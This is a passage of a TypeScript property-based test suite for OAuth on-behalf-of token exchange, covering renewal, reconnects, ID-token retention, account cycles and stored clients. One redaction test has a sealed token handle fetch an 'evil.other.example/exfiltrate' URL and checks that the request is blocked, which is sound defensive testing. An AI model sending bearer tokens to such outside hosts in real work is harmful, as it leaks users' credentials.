          afterRelease.run = h
            .connected({
              ...serviceClient,
              subjectAccount: replacement.id,
              reconnectAccount: account.id,
            })
            .pipe(Effect.andThen(h.advance(61 * second)), Effect.orDie);
          service.refuseNext = true;
          yield* h.advance(61 * second);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "for_subject_2" });
          expect(
            h.requestsTo(serviceTokenUrl).map(({ form }) => form[subjectParameter[grant]]),
          ).toEqual(["subject_1", "subject_1", "subject_2", "subject_2"]);
          expect(service.subjects).toBe(2);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "refused-exchange-waits-for-subject-account": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const idp = { tokens: 0 };
      const service = { tokens: 0, revoked: new Set<string>() };
      const server: TokenServer = ({ url, form }) => {
        if (url === idpTokenUrl) {
          idp.tokens += 1;
          return issued({
            access_token: `idp_access_${idp.tokens}`,
            refresh_token: `idp_refresh_${idp.tokens}`,
            expires_in: 3600,
          });
        }
        if (url !== serviceTokenUrl) return unknownEndpoint;
        if (service.revoked.has(form[subjectParameter[grant]] ?? ""))
          return refused("invalid_grant", "subject token revoked");
        service.tokens += 1;
        return issued({ access_token: `obo_${service.tokens}`, expires_in: 10 });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const exchanges = () => h.requestsTo(serviceTokenUrl).length;
          yield* h.require("idp", browserIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.signIn(idpClient);
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });

          service.revoked.add("idp_access_1");
          yield* h.advance(second);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_2" });
          expect(idp.tokens).toBe(2);

          const waiting = {
            _tag: "OAuthRenewalFailed",
            account: account.id,
            reason: "renewal_rejected",
          };
          service.revoked.add("idp_access_2");
          yield* h.advance(5 * second);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_2" });
          const sent = exchanges();

          for (const _ of [1, 2, 3]) {
            yield* h.advance(5 * second);
            expect(yield* settled(h.resolve(account.id))).toMatchObject(waiting);
          }
          expect(yield* reported(h.renewRejected(account.id, "obo_2"))).toMatchObject(waiting);
          expect(exchanges()).toBe(sent);
          expect(idp.tokens).toBe(2);
          expect(yield* h.signInState(account.id)).toBe("saved");

          yield* h.advance(31 * second);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_3" });
          expect(idp.tokens).toBe(3);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "final-refusal-needs-reconnect": property(
    { grant: OboGrant },
    ({ grant }, { setup }) =>
      Effect.forEach(["another_token", "same_token"] as const, (subjectRenewal) => {
        const idp = { tokens: 0 };
        const service = { tokens: 0, refuses: false };
        const server: TokenServer = ({ url }) => {
          if (url === idpTokenUrl) {
            idp.tokens += 1;
            return issued({
              access_token:
                subjectRenewal === "same_token" ? "idp_access" : `idp_access_${idp.tokens}`,
              refresh_token: `idp_refresh_${idp.tokens}`,
              expires_in: 3600,
            });
          }
          if (url !== serviceTokenUrl) return unknownEndpoint;
          if (service.refuses) return refused("invalid_grant", "audience not allowed");
          service.tokens += 1;
          return issued({ access_token: `obo_${service.tokens}`, expires_in: 1200 });
        };

        return withHarness(setup, { server }, (h) =>
          Effect.gen(function* () {
            yield* h.require("idp", browserIdp);
            yield* h.require("service", exchangingService(grant));
            const subject = yield* h.signIn(idpClient);
            const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
            const exchangesAtConnect = h.requestsTo(serviceTokenUrl).length;
            const reconnectRequired = { _tag: "OAuthReconnectRequired", account: account.id };

            service.refuses = true;
            yield* h.advance(21 * minute);
            expect(yield* settled(h.resolve(account.id))).toMatchObject(reconnectRequired);
            expect(h.requestsTo(serviceTokenUrl).length - exchangesAtConnect).toBe(
              subjectRenewal === "same_token" ? 1 : 2,
            );
            expect(idp.tokens).toBe(2);
            expect(yield* h.signInState(account.id)).toBe("reconnect");

            service.refuses = false;
            const sent = h.requests.length;
            for (const wait of [second, minute, 61 * minute]) {
              yield* h.advance(wait);
              expect(yield* settled(h.resolve(account.id))).toMatchObject(reconnectRequired);
            }
            expect(h.requests).toHaveLength(sent);

            yield* h.connected({ ...serviceClient, reconnectAccount: account.id });
            expect(yield* h.signInState(account.id)).toBe("saved");
            expect(yield* fieldsOf(h.resolve(account.id))).toMatchObject({
              access_token: `obo_${service.tokens}`,
            });
          }),
        );
      }),
    { setup: setupDb, runs: 2 },
  ),

  "id-token-kept-only-for-a-binding": property(
    { grant: OboGrant, ended: Schema.Literals(["deleted", "rebound", "exchanges_access_token"]) },
    ({ grant, ended }, { setup }) => {
      const idp = { tokens: 0 };
      const server: TokenServer = ({ url }) => {
        if (url === idpTokenUrl) {
          idp.tokens += 1;
          return issued({
            access_token: `idp_access_${idp.tokens}`,
            refresh_token: `idp_refresh_${idp.tokens}`,
            id_token: `idp_id_${idp.tokens}`,
            expires_in: 3600,
          });
        }
        return url === serviceTokenUrl
          ? issued({ access_token: "exchanged_access", id_token: "exchanged_id", expires_in: 1200 })
          : unknownEndpoint;
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const keepsNoIdToken = (account: AccountId, accessToken: string) =>
            Effect.gen(function* () {
              expect((yield* h.savedGrant(account))?.["idToken"]).toBeUndefined();
              expect(yield* h.savedFields(account)).toEqual({ access_token: accessToken });
            });
          yield* h.require("idp", browserIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.signIn(idpClient);
          yield* keepsNoIdToken(subject.id, "idp_access_1");

          yield* h.advance(61 * minute);
          expect(yield* fieldsOf(h.resolve(subject.id))).toEqual({ access_token: "idp_access_2" });
          yield* keepsNoIdToken(subject.id, "idp_access_2");

          expect(yield* reported(h.renewRejected(subject.id, "idp_access_2"))).toMatchObject({
            outcome: "renewed",
          });
          yield* keepsNoIdToken(subject.id, "idp_access_3");

          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
          expect(h.requestsTo(serviceTokenUrl).at(-1)?.form[subjectParameter[grant]]).toBe(
            "idp_access_3",
          );
          yield* keepsNoIdToken(subject.id, "idp_access_3");
          yield* keepsNoIdToken(account.id, "exchanged_access");

          const renewedSubject = Effect.gen(function* () {
            yield* h.advance(61 * minute);
            yield* h.resolve(subject.id);
            return (yield* h.savedGrant(subject.id))?.["idToken"];
          });
          yield* h.advance(31 * second);
          yield* h.require("service", exchangingService(grant, "id_token"));
          const exchanging = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
          expect((yield* h.savedGrant(subject.id))?.["idToken"]).toBe(`idp_id_${idp.tokens}`);
          expect(yield* renewedSubject).toBe(`idp_id_${idp.tokens}`);
          expect(yield* h.savedFields(subject.id)).toEqual({
            access_token: `idp_access_${idp.tokens}`,
          });

          const reconnecting = { ...serviceClient, reconnectAccount: exchanging.id };
          if (ended === "deleted")
            yield* h.accounts.remove({ owner: ownerA, account: exchanging.id });
          if (ended === "rebound")
            yield* h.connected({
              ...reconnecting,
              subjectAccount: (yield* h.signIn(idpClient)).id,
            });
          if (ended === "exchanges_access_token") {
            yield* h.require("service", exchangingService(grant));
            yield* h.connected(reconnecting);
          }
          expect(yield* renewedSubject).toBeUndefined();
          yield* keepsNoIdToken(subject.id, `idp_access_${idp.tokens}`);
          yield* h.signIn({ ...idpClient, reconnectAccount: subject.id });
          yield* keepsNoIdToken(subject.id, `idp_access_${idp.tokens}`);
        }),
      );
    },
    { setup: setupDb, runs: 6 },
  ),

  "id-token-binding-proved-at-connect": property(
    { grant: OboGrant },
    ({ grant }, { setup }) =>
      Effect.forEach(["refresh_omits_id_token", "no_refresh_token", "no_user"] as const, (kind) => {
        const idp = { tokens: 0 };
        const server: TokenServer = ({ url, form }) => {
          if (url === idpTokenUrl) {
            idp.tokens += 1;
            return issued({
              access_token: `idp_access_${idp.tokens}`,
              ...(kind === "refresh_omits_id_token"
                ? { refresh_token: `idp_refresh_${idp.tokens}` }
                : {}),
              ...(form["grant_type"] === "authorization_code" ? { id_token: "idp_id_1" } : {}),
              expires_in: 3600,
            });
          }
          return url === serviceTokenUrl
            ? issued({ access_token: "exchanged_access", expires_in: 1200 })
            : unknownEndpoint;
        };

        return withHarness(setup, { server }, (h) =>
          Effect.gen(function* () {
            yield* h.require("idp", kind === "no_user" ? machineIdp : browserIdp);
            yield* h.require("service", exchangingService(grant, "id_token"));
            const subject =
              kind === "no_user" ? yield* h.connected(idpClient) : yield* h.signIn(idpClient);
            const binding = { ...serviceClient, subjectAccount: subject.id };

            const renewed = kind === "refresh_omits_id_token";
            expect(yield* connectOutcome(h.connect(binding))).toBe("subject_id_token_unavailable");
            expect(idp.tokens).toBe(renewed ? 2 : 1);
            const sent = h.requests.length;
            expect(yield* connectOutcome(h.connect(binding))).toBe(
              renewed ? "rate_limited" : "subject_id_token_unavailable",
            );
            expect(h.requests).toHaveLength(sent);
            yield* h.advance(31 * second);
            expect(yield* connectOutcome(h.connect(binding))).toBe("subject_id_token_unavailable");
            expect(idp.tokens).toBe(renewed ? 3 : 1);
            expect(h.requestsTo(serviceTokenUrl)).toHaveLength(0);
            expect((yield* h.savedGrant(subject.id))?.["idToken"]).toBeUndefined();
            expect(yield* h.signInState(subject.id)).toBe("saved");
          }),
        );
      }),
    { setup: setupDb, runs: 2 },
  ),

  "id-token-returns-after-refresh-without-one": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const idp = { tokens: 0, issuesIdToken: true, refreshes: true };
      const service = { tokens: 0 };
      const server: TokenServer = ({ url, form }) => {
        if (url === idpTokenUrl) {
          if (form["grant_type"] === "refresh_token" && !idp.refreshes)
            return refused("invalid_grant", "refresh token revoked");
          idp.tokens += 1;
          return issued({
            access_token: `idp_access_${idp.tokens}`,
            refresh_token: `idp_refresh_${idp.tokens}`,
            ...(idp.issuesIdToken ? { id_token: `idp_id_${idp.tokens}` } : {}),
            expires_in: 3600,
          });
        }
        if (url !== serviceTokenUrl) return unknownEndpoint;
        service.tokens += 1;
        return issued({ access_token: `obo_${service.tokens}`, expires_in: 1200 });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const reconnectSubject = (subject: AccountId) => ({
            _tag: "OAuthReconnectRequired",
            account: subject,
          });
          const exchanged = () =>
            h.requestsTo(serviceTokenUrl).at(-1)?.form[subjectParameter[grant]];
          yield* h.require("idp", browserIdp);
          yield* h.require("service", exchangingService(grant, "id_token"));
          const subject = yield* h.signIn(idpClient);
          const kept = (idToken: string | undefined) =>
            Effect.gen(function* () {
              const saved = yield* h.savedGrant(subject.id);
              expect(saved?.["idToken"]).toBe(idToken);
              expect(yield* h.savedFields(subject.id)).toEqual({
                access_token: `idp_access_${idp.tokens}`,
              });
              if (idToken !== undefined)
                expect(yield* h.grantContains(subject.id, idToken)).toBe(false);
            });
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
          expect(idp.tokens).toBe(2);
          expect(exchanged()).toBe("idp_id_2");
          yield* kept("idp_id_2");

          idp.issuesIdToken = false;
          yield* h.advance(61 * minute);
          expect(yield* settled(h.resolve(account.id))).toMatchObject(reconnectSubject(subject.id));
          yield* kept(undefined);

          idp.issuesIdToken = true;
          yield* h.advance(61 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_2" });
          expect(idp.tokens).toBe(5);
          expect(exchanged()).toBe("idp_id_5");
          yield* kept("idp_id_5");
          expect(yield* h.signInState(account.id)).toBe("saved");

          yield* h.signIn({ ...idpClient, reconnectAccount: subject.id });
          expect(idp.tokens).toBe(6);
          yield* kept("idp_id_6");
          yield* h.advance(21 * minute);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_3" });
          expect(idp.tokens).toBe(6);
          expect(exchanged()).toBe("idp_id_6");

          idp.refreshes = false;
          expect(yield* reported(h.renewRejected(subject.id, "idp_access_6"))).toMatchObject(
            reconnectSubject(subject.id),
          );
          expect(yield* h.signInState(subject.id)).toBe("reconnect");
          yield* h.advance(19 * minute + 45 * second);
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_3" });
          yield* h.advance(minute);
          expect(yield* settled(h.resolve(account.id))).toMatchObject(reconnectSubject(subject.id));
          expect(yield* h.signInState(account.id)).toBe("reconnect");
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "subject-account-use-rechecked-after-renewal": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const idp = { tokens: 0, onRefresh: () => {} };
      const server: TokenServer = ({ url, form }) => {
        if (url === idpTokenUrl) {
          if (form["grant_type"] === "refresh_token") idp.onRefresh();
          idp.tokens += 1;
          return issued({
            access_token: `idp_access_${idp.tokens}`,
            refresh_token: `idp_refresh_${idp.tokens}`,
            expires_in: 3600,
          });
        }
        return url === serviceTokenUrl
          ? issued({ access_token: "exchanged_access", expires_in: 1200 })
          : unknownEndpoint;
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const refused = { _tag: "AccountUseRefused" };
          yield* h.require("idp", browserIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.signIn(idpClient);
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });
          const exchanges = h.requestsTo(serviceTokenUrl).length;

          idp.onRefresh = () => h.refuseUse(subject.id);
          yield* h.advance(61 * minute);
          expect(yield* settled(h.use(account.id))).toMatchObject(refused);
          expect(idp.tokens).toBe(2);
          expect(h.requestsTo(serviceTokenUrl)).toHaveLength(exchanges);

          yield* h.advance(61 * minute);
          expect(yield* settled(h.use(account.id))).toMatchObject(refused);
          expect(yield* settled(h.resolve(account.id))).toMatchObject({
            _tag: "AccountNotLinkedToApp",
          });
          expect(idp.tokens).toBe(2);
          expect(h.requestsTo(serviceTokenUrl)).toHaveLength(exchanges);

          idp.onRefresh = () => {};
          h.allowUse(subject.id);
          expect(yield* settled(h.use(account.id))).toHaveLength(1);
          expect(h.requestsTo(serviceTokenUrl).at(-1)?.form[subjectParameter[grant]]).toBe(
            "idp_access_3",
          );
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "managed-tokens-stay-with-the-operator": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const operator = Schema.decodeUnknownSync(FirstPartyOAuthClient)({
        id: "managed",
        label: "Managed sign-in",
        server: { authorizationUrl: idpAuthorizationUrl, tokenUrl: idpTokenUrl },
        clientId: "operator-client",
        clientSecret: "operator-secret",
        tokenEndpointAuthMethod: "client_secret_basic",
        defaultScopes: ["openid", "offline_access"],
        placement: { hosts: ["api.idp.example"] },
      });
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl
          ? issued({ access_token: "user_access", id_token: "user_id", refresh_token: "renew" })
          : issued({ access_token: "exchanged", expires_in: 600 });
      return withHarness(setup, { server, firstPartyClients: [operator] }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", browserIdp);
          const subject = yield* h.signIn(idpClient);
          const dependents = [];
          for (const field of ["access_token", "id_token"] as const) {
            yield* h.require("service", exchangingService(grant, field));
            dependents.push(yield* h.connected({ ...serviceClient, subjectAccount: subject.id }));
          }
          yield* h.signIn({ slot: "idp", method: "sign-in", reconnectAccount: subject.id });
          const managed = yield* h.savedGrant(subject.id);
          expect(managed?.["firstParty"]).toBe(operator.id);
          expect(managed?.["idToken"]).toBeUndefined();
          expect(yield* fieldsOf(h.resolve(subject.id))).toEqual({ access_token: "user_access" });
          const sent = h.requests.length;
          for (const field of ["access_token", "id_token"] as const) {
            expect(
              yield* h.accounts.subjectAccountOptions({ owner: ownerA, field }),
            ).not.toContainEqual(expect.objectContaining({ id: subject.id }));
            yield* h.require("service", exchangingService(grant, field));
            expect(
              yield* connectOutcome(h.connect({ ...serviceClient, subjectAccount: subject.id })),
            ).toBe("subject_token_unavailable");
          }
          yield* h.advance(11 * minute);
          for (const dependent of dependents)
            expect(yield* settled(h.resolve(dependent.id))).toMatchObject({
              _tag: "AccountNotLinkedToApp",
            });
          expect(h.requests).toHaveLength(sent);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "subject-account-cycle-and-delete-guard": property(
    { grant: OboGrant, siblings: Schema.Int.check(Schema.isBetween({ minimum: 0, maximum: 3 })) },
    ({ grant, siblings }, { setup }) => {
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl || url === serviceTokenUrl
          ? issued({ access_token: "issued_access", expires_in: 3600 })
          : unknownEndpoint;

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const remove = (account: AccountId) =>
            settled(h.accounts.remove({ owner: ownerA, account }));
          const vault = providerDefinition("vault", { token: secretsMethod(["access_token"]) });
          yield* h.require("idp", machineIdp);
          yield* h.require("idp", machineIdp, appB);
          yield* h.require("vault", vault);
          yield* h.require("service", exchangingService(grant));

          const secrets = yield* h.connectSecrets({
            slot: "vault",
            fields: { access_token: "vault_token" },
          });
          const anothers = yield* h.connected({ ...idpClient, owner: ownerB, app: appB });
          for (const ineligible of [secrets, anothers])
            expect(
              yield* connectOutcome(h.connect({ ...serviceClient, subjectAccount: ineligible.id })),
            ).toBe("subject_token_unavailable");

          const root = yield* h.connected(idpClient);
          const first = yield* h.connected({ ...serviceClient, subjectAccount: root.id });
          const second = yield* h.connected({ ...serviceClient, subjectAccount: first.id });
          const beside = yield* Effect.forEach(Array.from({ length: siblings }), () =>
            h.connected({ ...serviceClient, subjectAccount: root.id }),
          );

          const loops = [first.id, second.id].map((subjectAccount) =>
            connectOutcome(
              h.connect({ ...serviceClient, reconnectAccount: first.id, subjectAccount }),
            ),
          );
          expect(yield* Effect.all(loops)).toEqual(loops.map(() => "subject_token_unavailable"));
          yield* h.advance(61 * minute);
          expect(yield* Effect.all(loops)).toEqual(loops.map(() => "subject_token_unavailable"));
          expect(yield* fieldsOf(h.resolve(second.id))).toEqual({ access_token: "issued_access" });

          const dependents = [first, ...beside].map((dependent) => dependent.id).toSorted();
          expect(yield* remove(root.id)).toMatchObject({
            _tag: "AccountSubjectInUse",
            account: root.id,
            dependents,
          });
          expect(yield* remove(first.id)).toMatchObject({
            _tag: "AccountSubjectInUse",
            dependents: [second.id],
          });
          for (const dependent of [second.id, ...dependents])
            expect(yield* remove(dependent)).toMatchObject({ account: dependent });
          expect(yield* remove(root.id)).toMatchObject({ account: root.id });
        }),
      );
    },
    { setup: setupDb, runs: 4 },
  ),

  "subject-account-cycle-under-concurrent-reconnects": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl || url === serviceTokenUrl
          ? issued({ access_token: "issued_access", expires_in: 3600 })
          : unknownEndpoint;

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const exchanging = (subjectAccount: AccountId) =>
            h.connected({ ...serviceClient, subjectAccount });
          const rebinding = (bindings: ReadonlyArray<readonly [AccountId, AccountId]>) =>
            Effect.all(
              bindings.map(([reconnectAccount, subjectAccount]) =>
                connectOutcome(h.connect({ ...serviceClient, reconnectAccount, subjectAccount })),
              ),
              { concurrency: "unbounded" },
            );
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const root = yield* h.connected(idpClient);
          const b = yield* exchanging(root.id);
          const d = yield* exchanging(root.id);
          const a = yield* exchanging(b.id);
          const c = yield* exchanging(d.id);

          const closingFour = yield* rebinding([
            [b.id, c.id],
            [d.id, a.id],
          ]);
          expect(closingFour.toSorted()).toEqual(["completed", "subject_token_unavailable"]);

          const one = yield* exchanging(root.id);
          const other = yield* exchanging(root.id);
          const closingTwo = yield* rebinding([
            [one.id, other.id],
            [other.id, one.id],
          ]);
          expect(closingTwo.toSorted()).toEqual(["completed", "subject_token_unavailable"]);

          expect(h.advisoryLocksAtSave).toEqual([0, 1, 1, 1, 1, 1, 1, 1, 1]);

          const rebound = yield* exchanging(root.id);
          const elsewhere = yield* h.connected(idpClient);
          const reconnecting = { ...serviceClient, reconnectAccount: rebound.id };
          yield* Effect.all(
            [
              connectOutcome(h.connect(reconnecting)),
              connectOutcome(h.connect({ ...reconnecting, subjectAccount: elsewhere.id })),
            ],
            { concurrency: "unbounded" },
          );
          expect(
            yield* settled(h.accounts.remove({ owner: ownerA, account: elsewhere.id })),
          ).toMatchObject({ _tag: "AccountSubjectInUse", dependents: [rebound.id] });
          for (const account of [a, b, c, d, one, other])
            expect(yield* fieldsOf(h.resolve(account.id))).toEqual({
              access_token: "issued_access",
            });
        }),
      );
    },
    { setup: setupDb, runs: 4 },
  ),

  "renew-rejected-window-and-taxonomy": property(
    { grant: OboGrant, transientStatus: Schema.Literals([503, 429]) },
    ({ grant, transientStatus }, { setup }) => {
      const service: { answers: "tokens" | "transient" | "invalid_grant"; tokens: number } = {
        answers: "tokens",
        tokens: 0,
      };
      const server: TokenServer = ({ url }) => {
        if (url === idpTokenUrl) return issued({ access_token: "idp_access" });
        if (url !== serviceTokenUrl) return unknownEndpoint;
        if (service.answers === "transient")
          return refused("temporarily_unavailable", undefined, {
            status: transientStatus,
            ...(transientStatus === 429 ? { headers: { "retry-after": "5" } } : {}),
          });
        if (service.answers === "invalid_grant")
          return refused("invalid_grant", "subject token revoked");
        service.tokens += 1;
        return issued({ access_token: `obo_${service.tokens}`, expires_in: 3600 });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.connected(idpClient);
          const account = yield* h.connected({ ...serviceClient, subjectAccount: subject.id });

          const sentBeforeStaleReport = h.requests.length;
          expect(yield* reported(h.renewRejected(account.id, "an_older_token"))).toEqual({
            outcome: "newer",
            fields: { access_token: "obo_1" },
          });
          expect(h.requests).toHaveLength(sentBeforeStaleReport);

          expect(yield* reported(h.renewRejected(account.id, "obo_1"))).toEqual({
            outcome: "renewed",
            fields: { access_token: "obo_2" },
          });

          const sentBeforeDeferral = h.requests.length;
          yield* h.advance(10 * second);
          expect(yield* reported(h.renewRejected(account.id, "obo_2"))).toMatchObject({
            outcome: "deferred",
          });
          expect(h.requests).toHaveLength(sentBeforeDeferral);

          yield* h.advance(25 * second);
          service.answers = "transient";
          expect(yield* reported(h.renewRejected(account.id, "obo_2"))).toMatchObject({
            _tag: "OAuthRenewalFailed",
          });

          service.answers = "tokens";
          expect(yield* reported(h.renewRejected(account.id, "obo_2"))).toMatchObject({
            outcome: "deferred",
          });

          yield* h.advance(31 * second);
          expect(yield* reported(h.renewRejected(account.id, "obo_2"))).toEqual({
            outcome: "renewed",
            fields: { access_token: "obo_3" },
          });

          yield* h.advance(31 * second);
          service.answers = "invalid_grant";
          expect(yield* reported(h.renewRejected(account.id, "obo_3"))).toMatchObject({
            _tag: "OAuthReconnectRequired",
          });

          service.answers = "tokens";
          yield* h.advance(61 * minute);
          expect(yield* settled(h.resolve(account.id))).toMatchObject({
            _tag: "OAuthReconnectRequired",
          });

          expect(
            yield* connectOutcome(h.connect({ ...serviceClient, reconnectAccount: account.id })),
          ).toBe("completed");
          expect(h.requests.at(-1)?.form[subjectParameter[grant]]).toBe("idp_access");
          expect(yield* fieldsOf(h.resolve(account.id))).toEqual({ access_token: "obo_4" });
        }),
      );
    },
    { setup: setupDb, runs: 8 },
  ),

  "missing-and-rejected-subject-errors": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const service: { answers: "tokens" | "invalid_grant" | "unsupported" } = {
        answers: "tokens",
      };
      const server: TokenServer = ({ url }) => {
        if (url === idpTokenUrl) return issued({ access_token: "idp_access" });
        if (url !== serviceTokenUrl) return unknownEndpoint;
        if (service.answers === "invalid_grant")
          return refused("invalid_grant", "subject token revoked");
        if (service.answers === "unsupported")
          return refused("unsupported_grant_type", "grant type disabled");
        return issued({ access_token: "exchanged_access", expires_in: 3600 });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("service", exchangingService(grant));
          expect(yield* connectOutcome(h.connect(serviceClient))).toBe("subject_token_unavailable");
          expect(h.requests).toHaveLength(0);

          yield* h.require("idp", machineIdp);
          const subject = yield* h.connected(idpClient);
          const connecting = { ...serviceClient, subjectAccount: subject.id };
          service.answers = "invalid_grant";
          expect(yield* connectOutcome(h.connect(connecting))).toBe("subject_token_rejected");

          service.answers = "unsupported";
          expect(yield* connectOutcome(h.connect(connecting))).toBe("unsupported");

          service.answers = "tokens";
          const account = yield* h.connected(connecting);
          yield* h.advance(61 * minute);
          service.answers = "unsupported";
          expect(yield* settled(h.resolve(account.id))).toMatchObject({
            _tag: "OAuthRenewalFailed",
            reason: "renewal_rejected",
          });

          const sent = h.requests.length;
          expect(
            yield* connectOutcome(h.connect({ ...idpClient, subjectAccount: subject.id })),
          ).toMatchObject({ _tag: "AuthMethodInvalid", method: "sign-in" });
          expect(h.requests).toHaveLength(sent);
        }),
      );
    },
    { setup: setupDb, runs: 4 },
  ),

  "service-error-redaction-and-sealed-handles": property(
    { grant: OboGrant, secretSuffix: Schema.Literals(["alpha", "beta", "gamma"]) },
    ({ grant, secretSuffix }, { setup }) => {
      const clientSecret = `client_secret_${secretSuffix}_999`;
      const subjectSecret = `subject_secret_${secretSuffix}_777`;
      const exchangedToken = `exchanged_access_${secretSuffix}_555`;
      const service: { answers: "tokens" | "echoed_secrets" } = { answers: "echoed_secrets" };
      const server: TokenServer = ({ url }) => {
        if (url === idpTokenUrl) return issued({ access_token: subjectSecret });
        if (url !== serviceTokenUrl) return unknownEndpoint;
        if (service.answers === "echoed_secrets")
          return refused(
            "invalid_grant",
            `refused ${subjectSecret} as ${subjectParameter[grant]}=${subjectSecret} from client_secret=${clientSecret}`,
          );
        return issued({ access_token: exchangedToken, expires_in: 3600 });
      };
      const exchanging = exchangingService(grant);

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchanging);
          const subject = yield* h.connected(idpClient);
          const connecting = { ...serviceClient, clientSecret, subjectAccount: subject.id };
          const rejected = yield* settled(h.connect(connecting));
          expect(rejected).toMatchObject({
            reason: "subject_token_rejected",
            serviceError: { error: "invalid_grant" },
          });
          expect(JSON.stringify(rejected)).toContain("[redacted]");
          expect(JSON.stringify(rejected)).not.toContain(subjectSecret);
          expect(JSON.stringify(rejected)).not.toContain(clientSecret);

          service.answers = "tokens";
          const account = yield* h.connected(connecting);
          const fields = Redacted.value((yield* h.resolve(account.id)).fields);
          const sealed = yield* sealedToken({
            app: { service: { id: account.id, provider: exchanging, method: "obo", fields } },
          });
          expect(sealed.handle).toMatch(/^exsec2_[0-9a-f]+_$/u);
          expect((yield* sealed.fetch("https://api.downstream.example/v1/items")).status).toBe(200);
          const elsewhere = yield* sealed.fetch("https://evil.other.example/exfiltrate");
          expect(elsewhere.status).toBe(networkRefusalStatus);
          expect(yield* Effect.promise(() => elsewhere.text())).not.toContain(exchangedToken);
          expect(sealed.sent).toEqual([`Bearer ${exchangedToken}`]);
        }),
      );
    },
    { setup: setupDb, runs: 6 },
  ),

  "stored-client-connects-and-public-is-refused": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const server: TokenServer = ({ url }) =>
        url === idpTokenUrl
          ? issued({ access_token: "idp_access" })
          : url === serviceTokenUrl
            ? issued({ access_token: "exchanged_access", expires_in: 3600 })
            : unknownEndpoint;

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          const exchanges = () => h.requestsTo(serviceTokenUrl);
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.connected(idpClient);
          const binding = { slot: "service", method: "obo", subjectAccount: subject.id };

          const saving = yield* h.connected({ ...serviceClient, ...binding, saveClient: true });
          const clients = yield* h.oauthClients.list({ owner: ownerA });
          expect(clients).toMatchObject([
            { clientId: serviceClient.clientId, source: "manual", hasSecret: true },
          ]);
          const stored = clients[0]?.id;
          if (stored === undefined) return;
          expect((yield* h.savedGrant(saving.id))?.["oauthClient"]).toBe(stored);

          const named = yield* settled(h.connected({ ...binding, storedClient: stored }));
          expect(named).toMatchObject({ method: "obo" });
          expect(exchanges().at(-1)?.headers["authorization"]).toBe(
            basic(serviceClient.clientId, serviceClient.clientSecret),
          );
          expect((yield* h.savedGrant(saving.id))?.["oauthClient"]).toBe(stored);

          const open = yield* h.oauthClients.register({
            owner: ownerA,
            issuer: HttpUrl.make(serviceTokenUrl),
            clientId: "public-client",
          });
          const sent = exchanges().length;
          expect(yield* connectOutcome(h.connect({ ...binding, storedClient: open.id }))).toBe(
            "invalid_client",
          );
          expect(exchanges()).toHaveLength(sent);

          for (const machine of [
            { ...idpClient, saveClient: true },
            { slot: idpClient.slot, method: idpClient.method, storedClient: stored },
          ])
            expect(yield* connectOutcome(h.connect(machine))).toBe("invalid_client");
          expect(yield* h.oauthClients.list({ owner: ownerA })).toHaveLength(2);
        }),
      );
    },
    { setup: setupDb, runs: 2 },
  ),

  "reconnect-uses-rotated-stored-client-secret": property(
    { grant: OboGrant },
    ({ grant }, { setup }) => {
      const service = { secret: "service-secret", tokens: 0 };
      const server: TokenServer = ({ url, headers }) => {
        if (url === idpTokenUrl) return issued({ access_token: "idp_access" });
        if (url !== serviceTokenUrl) return unknownEndpoint;
        if (headers["authorization"] !== basic(serviceClient.clientId, service.secret))
          return refused("invalid_client", "client secret expired", { status: 401 });
        service.tokens += 1;
        return issued({ access_token: `obo_${service.tokens}`, expires_in: 1200 });
      };

      return withHarness(setup, { server }, (h) =>
        Effect.gen(function* () {
          yield* h.require("idp", machineIdp);
          yield* h.require("service", exchangingService(grant));
          const subject = yield* h.connected(idpClient);
          const stored = yield* h.oauthClients.register({
            owner: ownerA,
